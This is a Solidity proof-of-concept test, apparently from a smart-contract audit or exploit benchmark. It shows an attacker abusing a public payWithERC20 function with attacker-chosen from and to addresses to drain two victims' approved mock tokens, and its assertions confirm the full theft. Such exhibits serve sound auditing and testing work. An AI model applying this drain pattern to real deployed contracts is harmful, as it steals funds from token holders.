// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        // Setup: admin enables two payment tokens with create-agent costs
        MockERC20 tokenA = new MockERC20();
        MockERC20 tokenB = new MockERC20();
        blueprint.addPaymentAddress(address(tokenA));
        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(tokenA), 1e18);
        blueprint.setCreateAgentTokenCost(address(tokenB), 5e17);

        // Victims approve blueprint and hold balances
        address victim1 = makeAddr("victim1");
        address victim2 = makeAddr("victim2");
        tokenA.mint(victim1, 100e18);
        tokenA.mint(victim2, 50e18);
        tokenB.mint(victim1, 30e18);
        tokenB.mint(victim2, 20e18);
        vm.startPrank(victim1);
        tokenA.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
        vm.startPrank(victim2);
        tokenA.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _impact("cond_victim_extra_approval", 1);

        // Attacker sweeps all enabled payment tokens for all victims
        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);

        address[] memory tokens = blueprint.getPaymentAddresses();
        address[2] memory victims = [victim1, victim2];
        for (uint256 i = 0; i < tokens.length; i++) {
            for (uint256 j = 0; j < victims.length; j++) {
                uint256 bal = MockERC20(tokens[i]).balanceOf(victims[j]);
                // public payWithERC20 with attacker-chosen from/to
                blueprint.payWithERC20(tokens[i], bal, victims[j], attacker);
            }
        }
        vm.stopPrank();

        uint256 gainA = tokenA.balanceOf(attacker);
        uint256 gainB = tokenB.balanceOf(attacker);
        _impact("token_decimals", 18);
        _impact("attacker_gain", gainA + gainB);
        _impact("victim_loss", gainA + gainB);

        // Assert harmful outcome: attacker drained all victims' tokens
        assertTrue(gainA == 150e18, "tokenA drain failed");
        assertTrue(gainB == 50e18, "tokenB drain failed");
        assertTrue(tokenA.balanceOf(victim1) == 0 && tokenA.balanceOf(victim2) == 0, "victims still hold tokenA");
        assertTrue(tokenB.balanceOf(victim1) == 0 && tokenB.balanceOf(victim2) == 0, "victims still hold tokenB");
    }
}
